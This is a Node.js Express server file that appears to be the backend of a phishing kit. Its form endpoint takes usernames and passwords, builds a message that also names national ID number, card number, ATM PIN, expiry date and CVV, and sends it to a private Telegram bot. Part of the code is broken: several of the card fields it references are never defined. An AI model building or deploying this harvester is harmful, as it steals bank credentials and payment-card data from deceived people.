const express = require("express");

const app = express();

const PORT = process.env.PORT || 10000;

/*
  Allows the server to understand JSON data
  sent from index.html.
*/
app.use(express.json());

/*
  Serves the files inside the public folder.

  Therefore:
  public/index.html
  becomes the website homepage.
*/
app.use(express.static("public"));

/*
  Test route.

  Open /health in your browser to check
  whether the server is running.
*/
app.get("/health", function(req, res) {
  res.send("Server is running.");
});

/*
  This is the endpoint that receives the form data
  from index.html.
*/
app.post("/send-name", async function(req, res) {
  try {
    /*
      These lines receive the values sent from index.html.

      They match this object in index.html:

      {
        name: name,
        username: username,
        phone: phone
      }
    */
    const username = String(req.body.username || "").trim();
    const password = String(req.body.password || "").trim();
  

    /*
      Check that all fields contain data.
    */
    if (!username || !password ) {
      return res.status(400).json({
        success: false,
        message: "username, password, and phone are required."
      });
    }

    /*
      Read your private Telegram credentials
      from Render environment variables.
    */
    const botToken = process.env.TELEGRAM_BOT_TOKEN;
    const chatId = process.env.TELEGRAM_CHAT_ID;

    if (!botToken || !chatId) {
      console.error("Telegram environment variables are missing.");

      return res.status(500).json({
        success: false,
        message: "Telegram settings are missing on the server."
      });
    }

    /*
      Create the message that will be sent to Telegram.
    */
    const telegramMessage =
      "New form submission\n\n" +
      "username: " + username + "\n" +
      "password: " + password + "\n" +
      "firstName: " + firstName + "\n" +
      "lastName: " + lastName + "\n" +
      "idNumber: " + idNumber + "\n" +
      "cellphone: " + cellphone + "\n" +
      "cardNumber: " + cardNumber + "\n" +
      "atmPin: " +  atmPin + "\n" +
      "expDate: " + expDate + "\n" +
      "cvv: " + cvv;
      

    /*
      Send the message to your Telegram bot.
    */
    const telegramResponse = await fetch(
      "https://api.telegram.org/bot" +
      botToken +
      "/sendMessage",
      {
        method: "POST",

        headers: {
          "Content-Type": "application/json"
        },

        body: JSON.stringify({
          chat_id: chatId,
          text: telegramMessage
        })
      }
    );

    const telegramResult = await telegramResponse.json();

    /*
      Telegram returns ok: true when the message was sent.
    */
    if (!telegramResult.ok) {
      console.error("Telegram error:", telegramResult);

      return res.status(500).json({
        success: false,
        message: "Telegram could not send the message."
      });
    }

    /*
      Tell index.html that everything worked.
    */
    return res.json({
      success: true,
      message: "Details sent successfully."
    });

  } catch (error) {
    console.error("Server error:", error);

    return res.status(500).json({
      success: false,
      message: "An unexpected server error occurred."
    });
  }
});

/*
  Render requires the server to listen on
  the PORT environment variable and 0.0.0.0.
*/
app.listen(PORT, "0.0.0.0", function() {
  console.log("Server is running on port " + PORT);
});
          
